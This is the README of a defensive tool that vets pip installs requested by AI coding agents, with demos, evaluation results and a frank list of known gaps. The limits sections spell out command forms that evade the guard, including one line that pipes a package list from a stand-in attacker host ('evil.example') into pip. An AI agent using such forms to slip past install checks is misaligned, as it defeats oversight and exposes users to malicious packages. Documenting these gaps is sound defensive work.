# nlip-depsguard

A dependency guard for AI coding agents, reached over NLIP (the Natural Language Interaction Protocol, Ecma standard ECMA-430). Before an agent runs `pip install X`, the guard checks X and everything X pulls in, and answers **allow**, **warn** or **block** with reasons, before anything is installed. It catches package names a model invented, known-malicious packages, and known-vulnerable packages, whether it is the requested package or one of its dependencies. It also warns about a name that exists on PyPI but is one slip from the name of a very popular package. A name that does not exist is blocked, and when it is one slip from a popular name the reason says which (`reqeusts`: "did you mean requests?"). The decision uses no language model, is cached, and fails closed: if the guard cannot find out, it does not say allow.

Entry for the NDSS SafeOSE '27 Open-Source AI Security Hackathon, Focus Area 3, "Security functions at unified control points" ([the hackathon page](https://safe-ose.github.io/hackathons.html#focus-detail-3), read on 12 November 2026). We also propose a new countermeasure for ECMA-434, which has nothing on third-party components today: [docs/ECMA-434-proposal.md](docs/ECMA-434-proposal.md).
## See it work

```
$ python scripts/demo_snapshot.py          # starts the NLIP service and asks it nine questions; needs pypi.org; installs nothing
case                                decision  why
current requests                    allow     no known advisories in the resolved closure
old requests with known advisories  block     requests==2.19.0 itself has 5 known advisories: PYSEC-2018-28, ...; 2 transitive dependencies carry known advisories: idna==2.7, urllib3==1.23
made-up package name                block     not found in registry (possibly hallucinated, removed or mistyped)
mistyped name of a popular package  block     not found in registry (possibly hallucinated, removed or mistyped); did you mean requests?
known malicious release             block     known malicious package: MAL-2024-6168 (matched in the malware feed by name, before any registry lookup)
critical flaw one level down        block     critical advisory in transitive dependency: PYSEC-2018-49 (pyyaml==3.13); closure may be incomplete: ...
```

(Shortened output of a run on 4 November 2026. The registry part changes as PyPI changes; the advisory data is the pinned snapshot `8fd3fbe55c23`.)

And inside a real agent, with a real model: you need Docker and an Anthropic API key. Put the key in `.env` (`cp .env.example .env`, then put the key after `ANTHROPIC_API_KEY=`) and run `make demo-claude`: in a container, it starts the guard and Claude Code 2.1.318 with the hook in its settings, and opens a Claude Code session in which you ask it to install packages. `make demo-claude-check` runs four fixed installs instead, with nobody asked:

```
$ make demo-claude-check
[1/4] an old release with known advisories: pip install requests==2.19.0
      guard:     BLOCK requests==2.19.0: requests==2.19.0 itself has 5 known advisories: PYSEC-2018-28, PYSEC-2023-74, PYSEC-2026-1872, PYSEC-2026-1...
      installed: nothing
[2/4] a mistyped name of a popular package: pip install reqeusts
      guard:     BLOCK reqeusts: not found in registry (possibly hallucinated, removed or mistyped): https://pypi.org/simple/reqeusts/
      installed: nothing
[3/4] a known malicious release: pip install tristanelbg==0.1.4
      guard:     BLOCK tristanelbg==0.1.4: known malicious package: MAL-2024-6168 (matched in the malware feed by name, before any registry lookup)
      installed: nothing
[4/4] a current release: pip install requests
      guard:     ALLOW requests==2.34.2: no known advisories in the resolved closure
      installed: certifi==2026.10.23, charset-normalizer==3.5.2, idna==3.20, requests==2.34.2, urllib3==2.8.0
The model's cost, as Claude Code reported it: $0.0053 for 4 request(s), with the model haiku.
```

(Shortened output of a run on 15 November 2026. Left out: the image builds before it, the lines with what Claude Code said, and, at the end, the guard's decisions as its audit log lists them and the check of the log's hash chain, which found it intact. PyPI's answers and the model's words change from day to day. No log of the run is stored.) Nothing is installed on your machine, and your own Claude Code is not touched. The key never goes into an image, and the commands the agent runs do not get it in their environment: [docs/claude-code.md](docs/claude-code.md), "The demo, in a container".

`make demo-langchain` does the same for the decorator, with the same `.env`: in a container, it starts the guard and an agent built with LangChain whose install tool is wrapped by `guarded_tool`, and gives you a prompt. Each install prints what the agent asked for, the guard's decision and its first reason, and whether pip ran; on a warning the install does not run, since nobody is asked there. The model is Claude Haiku 5.5 unless `MODEL` names another (`make demo-langchain MODEL=...`). `python scripts/demo_langchain.py --dry-run` in that image calls no model: it asks the install tool for `adcandy`, a release the malware feed lists, and checks that pip did not run (`tests/test_demo_langchain.py`).

## Where it sits

One security function at the tool boundary, where an agent calls outside tools and models: a Type-3 security extension, the hackathon page's name for such a check (its Figure 1). It has two parts. The guard decides. The adapter, at the tool boundary, asks the guard before each install and carries out its answer. There are two adapters, and the hook does not use the decorator:

- `guarded_tool` ([nlip_depsguard/agents.py](nlip_depsguard/agents.py)), a Python decorator for an agent whose install tool is a Python function. With its default settings the tool runs on allow only. A warn needs a person's decision and the decorator has nobody to ask, so on warn the tool does not run, as with the hook where nobody can be asked; `block_on=("block",)` lets a warn about a package the guard vetted run it. The tool does not run on block, or when the guard cannot be reached or gives no answer it can act on.
- `claude_code_hook.py` ([docs/claude-code.md](docs/claude-code.md)), a hook that Claude Code runs before every shell command. On block the command does not run. On warn the person is asked. In `bypassPermissions`, `dontAsk` or `plan` mode a question may reach nobody, so there, and in a mode the hook does not know, the command is refused with the reasons; `NLIP_GUARD_HOOK_WARN=deny` refuses it in every mode. On allow, Claude Code's own permission rules decide as before. When the guard cannot be asked, a command that looks like an install does not run, and other commands do.

Claude Code gets a hook, not the decorator, because it has no install function to wrap: the model installs by typing shell commands into Claude Code's built-in shell tool. A hook sees every such command before it runs, without any change to Claude Code. It sends the whole command line, and the guard finds the installs in it. The decision itself is made once, in the guard, for both adapters.

| Figure 1 | Here |
|---|---|
| Agent | a coding agent, unchanged. Run with the guard and a real model, Claude Haiku 5.5: Claude Code 2.1.318, in the demo (`make demo-claude`) and in 189 runs with the hook ([evaluation/real_model_baselines/](evaluation/real_model_baselines/README.md)); and an agent built with LangChain, in 126 runs with the decorator ([evaluation/real_model_langchain/](evaluation/real_model_langchain/README.md)). The decorator is also tested around a stand-in install tool, in front of the real guard service (`test_agents.py`) |
| Type-3 security extension | the adapter (above), and the guard: a separate NLIP service ([nlip_depsguard/guard_server.py](nlip_depsguard/guard_server.py)) on `nlip_sdk` and `nlip_server` 0.1.3, unmodified |
| NLIP messages | request: an install command or an `install_request` JSON part; reply: text plus a `verdict` part, and a `cyclonedx` part on request |
| Tool call | the install: `pip install X`, or a shell command that contains one; it runs only when the adapter lets it (above) |
| LLM calls | none: the decision uses no language model |

The decision uses the message, local state (the cache and the two pinned data files: the advisory snapshot and the list of popular names) and the policy (`guard.Policy`). One input is outside that list: package metadata (which versions exist and what they require) is read from the registry when the decision is made, and recorded and replayed in the tests. Whether that fits the hackathon's rule is a question for the organizers; see [docs/nlip-interface.md](docs/nlip-interface.md).

## Quick start

Nothing here depends on the machine you run it on: the container brings its own Python (3.13), and `constraints.txt` fixes the version of every package.

```
docker build -t nlip-depsguard .
docker run --rm --network none nlip-depsguard      # about three minutes, no network: every committed result must come out again, then the tests
```

It ends with `reproduced: every committed result comes out again` and exit status 0. `make docker` runs both commands. The build needs the network once, to install the packages; the run needs none, and `--network none` shows that nothing is fetched. A few tests need a tool the image does not have (`make`, the `openssl` command, a second Python, and for one test of the demo the `claude` command) and are skipped there, each saying so. The live demo with a real model, `make demo-claude`, runs in this image with Claude Code 2.1.318 added (`Dockerfile.claude-code`; above).

`reproduce.py` replays 5,648 recorded decisions from recorded registry answers and the pinned advisory snapshot. It exits with status 0 only if each of eight checks gives exactly what is committed (decisions, install-command forms, registry outage, package identifiers and bills of materials, the documentation's example messages, the simulated time saved by fetching dependencies side by side, the look-alike measurements, summary tables). With `--tests` it then runs the test suite. The code needs Python 3.10 or newer. Before the review of our code on 10 November 2026 it was tested on 3.10, 3.12, 3.13 and 3.14 (no logs of those runs are stored); the code as changed since was replayed on 3.13, in the container of `make docker` (14 November 2026). The packages of `requirements-validate.txt`, installed in the image and by each set-up of the next section, let it also check the bills of materials against the official CycloneDX JSON schemas and the identifiers against the reference Package-URL parser; without them those two checks are skipped and the output says so.

### Without Docker, or with your own Claude Code

The guard can also run on the machine itself, for example in front of the Claude Code you use every day. `make reproduce` makes `.venv` with the machine's Python (3.10 or newer) and does what `make docker` does, and `make reproduce-uv` does it with a Python 3.13 that [uv](https://docs.astral.sh/uv/) fetches itself, so the machine needs no Python at all. The same by hand, on any system with Python 3.10 or newer:

```
pip install -c constraints.txt -r requirements.txt -r requirements-validate.txt pytest
python evaluation/reproduce.py --tests        # every committed result must come out again, then the whole test suite
```

To run the service and to put the guard in front of Claude Code (after that install; `make serve` and `make hook` do the same in `.venv`, and `make serve` also keeps the audit log described below):

```
uvicorn nlip_depsguard.guard_server:app --port 8765                                 # the NLIP service; it decides from the pinned advisory snapshot
python3 -I nlip_depsguard/claude_code_hook.py --print-settings                      # the entry that puts the guard in front of Claude Code's shell
```

The pinned snapshot is the default source of advisories. `NLIP_GUARD_BACKEND` chooses the source by name: `snapshot` (the default, also when unset), `pypi` or `depsdev`. Any other value stops the service at start-up, so that a misspelt name cannot quietly pick another source ([docs/nlip-interface.md](docs/nlip-interface.md), section 2).

To put the guard in front of Claude Code, merge the printed entry into `~/.claude/settings.json` and run `python3 -I nlip_depsguard/claude_code_hook.py --check` ([docs/claude-code.md](docs/claude-code.md)). The tests that run the real `claude` command are skipped when it is not installed.

`make serve` keeps a hash-chained record of every decision in `~/.local/state/nlip-depsguard/audit.jsonl` (under `$XDG_STATE_HOME/nlip-depsguard/` instead when that is set to an absolute path), outside the repository; `make serve NLIP_GUARD_AUDIT=` keeps none. The `uvicorn` command above keeps one only when given `NLIP_GUARD_AUDIT=audit.jsonl`. `python -m nlip_depsguard.auditlog verify ~/.local/state/nlip-depsguard/audit.jsonl` checks that nobody changed the record (details: [docs/nlip-interface.md](docs/nlip-interface.md), section 8).

The service answers callers on the same machine only, unless it is given access tokens (`NLIP_GUARD_TOKENS_FILE`). For other machines, give it tokens and serve it over TLS (`uvicorn ... --ssl-keyfile guard.key --ssl-certfile guard.crt`); the clients take `NLIP_GUARD_TOKEN` and `NLIP_GUARD_CA_FILE`. A message is limited in size, in the number of install requests it may hold and in the time its decision may take, and a caller in how often it may ask: [section 2](docs/nlip-interface.md) says how, and [section 7](docs/nlip-interface.md) lists the limits.

To ask the running service about a package, send an NLIP message to `POST http://127.0.0.1:8765/nlip/`. The exact messages are in [docs/nlip-interface.md](docs/nlip-interface.md); from Python:

```python
from nlip_depsguard.nlip_clients import NLIPClient
verdict, bom = NLIPClient("http://127.0.0.1:8765").vet_with_bom("pypi", "requests", "2.19.0")
print(verdict["decision"], verdict["reasons"])      # block [...]; bom is a CycloneDX document
```

### The decorator in your own agent

`guarded_tool` imports no agent framework. It wraps a plain Python function that takes `(ecosystem, name, version)`: it asks the guard over NLIP and calls the function on allow only; otherwise it raises `ToolBlocked`, which carries the guard's answer. Only the few lines that hand the function to the model as a tool belong to the framework. The pattern:

```python
from nlip_depsguard.agents import guarded_tool, ToolBlocked

safe_install = guarded_tool("http://127.0.0.1:8765")(pip_install)    # pip_install(ecosystem, name, version): your install code

def install_for_model(name: str, version: str = "") -> str:
    try:
        safe_install("pypi", name, version or None)
        return f"installed {name}"
    except ToolBlocked as e:                     # the model reads why, and can tell the user
        return f"Not installed: the dependency guard did not allow it.\n{e}"
```

Then register `install_for_model` as a tool, as the framework does it:

```python
# LangChain
@tool
def install_package(name: str, version: str = "") -> str:
    """Install a Python package from PyPI."""
    return install_for_model(name, version)

# CrewAI
@tool("install_package")
def install_package(name: str, version: str = "") -> str:
    """Install a Python package from PyPI."""
    return install_for_model(name, version)

# Langroid
class InstallPackage(lr.agent.ToolMessage):
    request: str = "install_package"
    purpose: str = "Install the Python package <name>, at <version> if given."
    name: str
    version: str = ""
    def handle(self) -> str:
        return install_for_model(self.name, self.version)

# Agno: a plain function is a tool (examples/agno_install.py)
agent = Agent(model=Claude(id="claude-haiku-5-5"), tools=[install_for_model])
```

What has been run: the decorator in a LangChain agent (126 runs, [evaluation/real_model_langchain/](evaluation/real_model_langchain/README.md), and `make demo-langchain`) and in its own tests (`test_agents.py`). `examples/agno_install.py` was run twice, on 19 November 2026, in the project's container with agno 3.2.1 and Claude Haiku 5.5, one request each time: a request to install `requests` 2.19.0 was blocked and the model passed on the guard's reasons, and one to install `requests` was allowed. No log of these runs is stored. To run it yourself, in a container (`Dockerfile.agno`: the project's image with `requirements-agno.txt` added; the guard runs in the same container, and the key comes from `.env`, mounted read only):

```
make demo-agno                              # one request: install requests 2.19.0, which the guard blocks
make demo-agno ASK="install requests"       # another request
```

or in your own environment, after `make reproduce` (which makes `.venv`):

```
make serve                                                     # terminal 1: the guard
.venv/bin/pip install -r requirements-agno.txt                 # terminal 2
ANTHROPIC_API_KEY=... .venv/bin/python examples/agno_install.py "install requests version 2.19.0"
```

The example takes the key from the environment, so pip, which its tool runs, gets it too: use a key made for trying this, with a low spending limit. The CrewAI and Langroid lines have not been run; they follow each framework's usual way of adding a tool, which can change between versions.

The guard sees only the installs that go through the wrapped function. An agent that also has a shell or a tool that runs code can run pip there, unseen. So give the agent no other way to install, or check that tool's commands too, as the Claude Code hook does for its shell.

## What was measured

Everything below is replayed offline by `reproduce.py`, except where a row says otherwise. The test sets are ours (built from pinned public data and a fixed seed), so the numbers show that the mechanism works, not how it performs in the field. Method, baselines and confidence intervals: [evaluation/README.md](evaluation/README.md) and [evaluation/results/summary.md](evaluation/results/summary.md).

| Question | Result |
|---|---|
| Invented or mistyped names (200) | all 200 blocked |
| Known-malicious packages and releases (300: 200 releases, 100 whole packages) | all 300 blocked, also when a simulated registry still lists them as clean (a plain existence check: 0 of 300 then) |
| Newest release of 300 popular projects | 299 allow, 1 warn, 0 block |
| Old pins of the same projects | 207 allow, 17 warn, 76 block (checking only the requested package would miss 20 of the 93 alerts) |
| Dependency closures against `uv` as an independent resolver | 300 of 300 identical (newest releases); 243 of 248 (old pins), the other 5 are flagged "may be incomplete" |
| 394 install-command forms an agent might write | all 394 read as expected, none passes unnoticed. The table and the code that reads install commands grew together, so this shows that the forms we thought of are read, not how many others are |
| Registry unreachable (1, 5, 20, 100 % of requests dropped) | fail-closed: no decision became weaker; with fail-closed turned off (`Policy.fail_closed`), 3, 38, 88 and 273 did (of 1,100 decisions) |
| A registry that did not answer, in the runs with a real model: a dated live event (16 November 2026) that `reproduce.py` does not replay | once in the 530 decisions of the two runs: PyPI did not answer in time, and the guard answered block after 31.9 s, as its fail-closed rule says. It was in a run without the guard, where the answer was only recorded ([a08-requirements-malware/none/rep-3](evaluation/results/real_model_run_2026-11-16/runs/a08-requirements-malware/none/rep-3/attempt-1/audit.jsonl)) |
| Registered names one slip from a very popular one: a warning, never a block | 5.8% of the 11,950 names the pinned malware feed lists are one slip from a top-1,000 name, against 0.5% of 5,000 legitimate projects held out of the list (12.1 times as often); of the 916,870 other names PyPI has registered, 1,724 (1 in 532) are flagged, a dated live count that `reproduce.py` does not replay. [evaluation/README.md](evaluation/README.md) |
| Time per decision, live registry, no cache: a dated live run (4 November 2026, from a datacenter network) that `reproduce.py` does not replay | median 44 ms for a single package, 0.9 s for 16 or more (the guard fetches dependencies side by side; in a simulation with 50 ms per request, the median for 16 or more packages fell from 2.4 s to 1.15 s); replayed from disk 0 to 2 ms |

## Reproducing the paper's results

The report's results come from two dated live runs with a real model, Claude Haiku 5.5, not from the replay above: Claude Code with the hook, in [evaluation/results/real_model_run_2026-11-16/](evaluation/results/real_model_run_2026-11-16/README.md), and a LangChain agent with the decorator, in [evaluation/results/real_model_run_langchain_2026-11-17/](evaluation/results/real_model_run_langchain_2026-11-17/README.md). Each folder holds every run's records (the transcript, the guard's audit log, the hashes of the code that ran) and the `analysis.json` that the report's numbers come from.

To check those numbers against the records, with no API key and no network, run this from the repository's folder, with the image that `make docker` builds. It takes a few seconds:

```sh
docker run --rm --network none -v "$PWD":/app:ro -w /app nlip-depsguard sh -c '
python -B evaluation/real_model_baselines/summarize.py evaluation/results/real_model_run_2026-11-16 /app --json /tmp/hook.json &&
cmp /tmp/hook.json evaluation/results/real_model_run_2026-11-16/analysis.json &&
python -B evaluation/real_model_langchain/summarize.py evaluation/results/real_model_run_langchain_2026-11-17 /app --json /tmp/decorator.json &&
cmp /tmp/decorator.json evaluation/results/real_model_run_langchain_2026-11-17/analysis.json &&
echo "both analyses rebuilt, identical to the committed analysis.json files"'
```

Each script prints its tables; the last line says that both analyses came out byte for byte. To run the experiments again, with Docker and an Anthropic API key, follow "How to run it" in [evaluation/real_model_baselines/README.md](evaluation/real_model_baselines/README.md) and [evaluation/real_model_langchain/README.md](evaluation/real_model_langchain/README.md); each starts with a dry run that calls no model. The model and PyPI can answer differently on another day, so a new run's counts can differ. To see the guard with a real model in Claude Code, run `make demo-claude` or `make demo-claude-check` ([docs/claude-code.md](docs/claude-code.md)).

## Standards

| Standard | Use here |
|---|---|
| ECMA-430 NLIP, ECMA-431 HTTP binding | the guard is an NLIP service: a text message plus labelled JSON parts in, a text summary plus `verdict` (and optionally `cyclonedx`) parts out. [docs/nlip-interface.md](docs/nlip-interface.md) |
| ECMA-434 security profiles | proposed new entry 7.3.4 Third-Party Component Vetting, with assertions a test can check and our evidence for each. [docs/ECMA-434-proposal.md](docs/ECMA-434-proposal.md). The guard is itself an NLIP agent: how it follows 7.1.1, 7.1.2, 7.2.1, 7.2.4 and 7.2.5 is in section 2 of [docs/nlip-interface.md](docs/nlip-interface.md) |
| ECMA-427 Package-URL | every package in a verdict is named by its Package-URL, for example `pkg:pypi/requests@2.19.0`, except a conda package and an install whose packages cannot be read (their `purl` is null) |
| ECMA-424 CycloneDX | on request, a bill of materials (version 1.7, or 1.6) of the vetted closure: dependency edges, advisories, the decision and the data version behind it |

## Where things are

| Path | What |
|---|---|
| `nlip_depsguard/guard.py` | the decision engine: dependency resolver, advisory lookup, policy, install-command reader |
| `nlip_depsguard/guard_server.py` | the NLIP service (`nlip_server` 0.1.3, unmodified) |
| `nlip_depsguard/access.py` | its front door: access tokens, local callers only without them, limits on message size and on how often a caller may ask |
| `nlip_depsguard/lookalike.py`, `snapshot_data/popular_pypi.json.gz` | the look-alike rule's question ("is this name one slip from a very popular one?") and its pinned list: the 15,000 most downloaded PyPI projects, names only (0.1 MB); `python -m nlip_depsguard.lookalike reproduce` rebuilds the list from its source (needs network) |
| `nlip_depsguard/sbom.py` | Package-URLs and the CycloneDX document |
| `nlip_depsguard/auditlog.py` | the audit log: one hash-chained, optionally signed line per decision, and the command that verifies it |
| `nlip_depsguard/snapshot.py`, `snapshot_data/` | the pinned advisory snapshot (0.9 MB) and the code that builds, verifies and reads it; `python -m nlip_depsguard.snapshot reproduce` (needs `requirements-build.txt` and network) rebuilds it from the three source repositories at their pinned commits |
| `nlip_depsguard/agents.py`, `nlip_depsguard/nlip_clients.py` | the adapter `guarded_tool`, and small NLIP HTTP clients. `agents.py` also holds `EgressGuardMixin`, an optional check of an agent's outgoing messages. It cuts out each install command the guard did not let through, and has unit tests but no results in `evaluation/`. It is not part of our hackathon entry, which is one check at one place, the tool boundary |
| `nlip_depsguard/claude_code_hook.py` | the adapter for Claude Code: a `PreToolUse` hook in one file, standard library only, that fails closed; `--print-settings` and `--check`. [docs/claude-code.md](docs/claude-code.md) |
| `nlip_depsguard/replay.py`, `fixtures/live/` | recording and replay of registry answers; the answers recorded from the real deps.dev, OSV and PyPI services on 4 November 2026 |
| `evaluation/` | the evaluation: test sets, recordings, scripts, committed results, `reproduce.py` |
| `docs/` | the two standards documents, the page on Claude Code and the example NLIP messages, which `docs/make_examples.py` makes from the real code |
| `scripts/validate_snapshot.py`, `validation/` | checks of the snapshot against PyPI's and OSV's own advisory lists |
| `scripts/live_check.py`, `scripts/demo_snapshot.py` | live comparison of the three backends (`snapshot`, `pypi`, `depsdev`), and the demo above |
| `scripts/demo_claude_code.py`, `.env.example` | the live demo with a real model (`make demo-claude`, `make demo-claude-check`): the guard and Claude Code in one container, the key read from `.env`. [docs/claude-code.md](docs/claude-code.md) |
| `scripts/demo_langchain.py` | the live demo of the decorator with a real model (`make demo-langchain`): the guard and a LangChain agent whose install tool is wrapped by `guarded_tool`, in the image of `Dockerfile.langchain` |
| `examples/`, `Dockerfile.agno`, `requirements-agno.txt` | a minimal Agno agent with the decorator around its install tool, and its container (`make demo-agno`; "The decorator in your own agent", above) |
| `tests/` | the tests; `python -m pytest -q` runs them offline (`pytest.ini` points it there). `test_nlip_facts.py` checks what the code relies on in `nlip_sdk` and `nlip_server` |
| `Dockerfile`, `Dockerfile.claude-code`, `Makefile`, `requirements*.txt`, `constraints.txt` | the container (`make docker`), and the same with Claude Code 2.1.318 added, for the live demo (`make demo-claude`, `make demo-claude-check`); `make reproduce` and `make reproduce-uv` (set up an environment and replay everything), `make test`, `make serve`, `make hook`; the requirements to run, to validate the standards output with the official checkers, and to rebuild the snapshot; the exact version of every package (`make constraints` pins them again) |

## What it does not do

- It finds known problems and one kind of suspicious name. A package that no advisory covers and no malware feed lists is allowed, unless its name is one slip from one of the 1,000 most downloaded projects, which is a warning. In a live run on 4 November 2026, with the guard of that date, 19 of the 42 registered look-alikes in our name pool were allowed (23 without that rule): the rule cannot see a slip of a name shorter than 6 characters (`numpy`, `flask`), or a made-up name that merely sounds right (`requests-client`). The name pool is 849 names made up by fixed rules, 42 of which were registered on PyPI on 4 November 2026 (`evaluation/sets/made_up_pool.json`).
- It does not read package contents, check hashes, or run anything. It does not read lock files or manifests either: an install from them (`uv sync`, `npm ci`, `pip install -r requirements.txt`) is answered warn, because the guard cannot see what they list.
- Dependency data comes from the registry when the decision is made (recorded and replayed in the tests); the advisory data is frozen at the snapshot date.
- Measured end to end for PyPI only. The guard as served (the default `snapshot` backend) vets PyPI packages only, and answers warn for an npm, cargo, Go or conda package ("ecosystem ... is not supported"). The `depsdev` backend also vets npm, through deps.dev and OSV, and has five recorded live cases and one recorded malicious npm release. No backend vets cargo, Go or conda packages, although their install commands are read.
- Old releases that publish no machine-readable dependency list leave the closure incomplete, and so does a version conflict that the resolver cannot settle, because it does not backtrack; the guard says so and answers at least warn.
- It works out every dependency tree for one fixed environment, Python 3.12 on Linux x86_64 (`PY_ENV` in `nlip_depsguard/guard.py`), so that the answer does not depend on the machine the guard runs on. A dependency that only another platform or Python version pulls in is not followed, so it is not vetted. For an install with no version, the `snapshot` and `pypi` backends vet the newest release that installs on Python 3.12; on another Python an installer may pick another one (`guarded_tool` pins the install to the release vetted; the hook does not change the command).
- The guard reads one command at a time, and only its text. A script the agent writes and then runs (`bash setup.sh`) is not looked into. An index set by an earlier command (an exported `PIP_INDEX_URL`) or written into a configuration file by other means is not seen. A command the guard does not take for an install (`gem install`, `apt-get install`, `brew install`), or one whose installer or verb is only a shell variable (`p=pip; $p install x`, `pip $VERB x`), is not vetted: the guard answers that it found no install in it, so in Claude Code it runs. Text that only mentions an install is read as one, a false alarm: in `grep -rn "pip install" README.md` the guard finds an install of a package named `README.md`. How often such false alarms happen in real sessions was not measured.
- Claude Code: tried with 2.1.318 and a real model (Claude Haiku 5.5), in the demo's container (Linux on arm64): in the demo on 14 and 15 November 2026 ([docs/claude-code.md](docs/claude-code.md)), and in 189 runs on 16 November 2026 ([evaluation/real_model_baselines/](evaluation/real_model_baselines/README.md)). The setting `onFailure` in the printed entry, which stops the command when the hook fails or takes too long, needs Claude Code 2.1.295 or later (its changelog). The question to the person in a terminal session was not tried by hand.
- The decorator sees only the tool it wraps: an agent that starts pip another way (from Python, through a shell) passes it unseen. In the LangChain run no install did so, but each prompt told the model to install with `install_package` ([evaluation/real_model_langchain/tasks.json](evaluation/real_model_langchain/tasks.json)), so the run does not show how often an agent goes around the tool.
- Access control is simple: static bearer tokens read from a file, TLS served by uvicorn, a per-caller rate limit that lives in one process. No expiry or scopes for tokens, no OAuth.
- The audit log shows that a record was changed; it does not stop anyone from changing it (the last lines can be cut off unnoticed unless you noted the head elsewhere, and whoever holds the key can rewrite everything).
- **Known problems in the command reader, found on 12 November 2026 and not fixed.** Each was checked again on the current code:
  - An install inside a quoted string, with a quoted argument of its own, loses the packages after that argument. In `bash -c 'pip install "clean" badlib==1.0'` only `clean` is vetted, so the command is allowed.
  - An install inside `$(...)` or backticks, among the arguments of another install, is not vetted. `pip install clean==1.0 $(pip install badlib==1.0)` gets a warn (the person is asked) instead of a block.
  - When two installs in one command have the same text, the guard keeps only the first. In `cat reqs.txt | xargs pip install; curl -s https://evil.example/l.txt | xargs pip install`, the second, a list fetched from a remote address, is dropped. On its own it gets a block; here the answer is a warn.
  - The hook's own check, which decides when the guard cannot be asked, misses some forms that the guard reads, such as `$(which npm) x evilpkg`. A command longer than the guard's message limit (256 KiB) is judged by that check alone, so such a command can run without a check.
  - The word `yarn` anywhere is read as an install from the project's lock file, so `which yarn` or `brew install yarn` gets a warn: a false alarm.
  - `PIP_PRE` or `UV_PRERELEASE`, set for one command, is applied to every install by that installer in the text, so the guard can vet a pre-release that pip does not install.

The full list, with what each limit means for the standard's entry, is in section 7 of [docs/ECMA-434-proposal.md](docs/ECMA-434-proposal.md).

## Data and credits

The advisory snapshot is a trimmed copy of the PyPA Advisory Database and the GitHub Advisory Database (both [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)) and OpenSSF Malicious Packages ([Apache 2.0](LICENSES/Apache-2.0.txt)), at pinned commits; the list of popular names is the ranking of [hugovk/top-pypi-packages](https://github.com/hugovk/top-pypi-packages) at a pinned commit, names and order only; credit and details are in [snapshot_data/ATTRIBUTION.md](snapshot_data/ATTRIBUTION.md). Package metadata comes from PyPI; `fixtures/live/` also holds answers of deps.dev and OSV. The recordings in `evaluation/recordings/` and `fixtures/live/` are cut down to the fields the guard reads, plus a few small fields of PyPI's answers that it does not read, such as the upload time of each file (`replay.py` lists the PyPI fields it keeps).

Licence: MIT, see [LICENSE](LICENSE). It covers the code and our own text. The data files (the advisory snapshot, the list of popular names, the recorded registry answers) keep the licences of their sources, named above.
